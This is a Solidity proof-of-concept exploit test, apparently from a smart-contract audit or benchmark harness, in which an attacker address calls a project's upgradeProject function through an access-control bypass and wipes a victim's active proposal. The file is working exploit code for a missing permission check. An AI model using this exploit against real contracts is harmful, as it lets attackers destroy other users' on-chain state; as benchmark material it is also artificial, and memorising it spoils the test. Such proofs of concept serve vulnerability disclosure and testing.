// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_234_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        address attacker = address(0xBAD);
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "base64RecParam", "https://server.example");

        (, bytes32 proposalBefore,) = blueprint.getProjectInfo(pid);
        assertTrue(proposalBefore != bytes32(0), "no active proposal");

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("upgradeProject(bytes32)")), pid
        );
        vm.prank(attacker);
        bool ok = _bypass("anyEOAUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, bytes32 proposalAfter,) = blueprint.getProjectInfo(pid);
        assertEq(proposalAfter, bytes32(0), "proposal not wiped");
    }
}
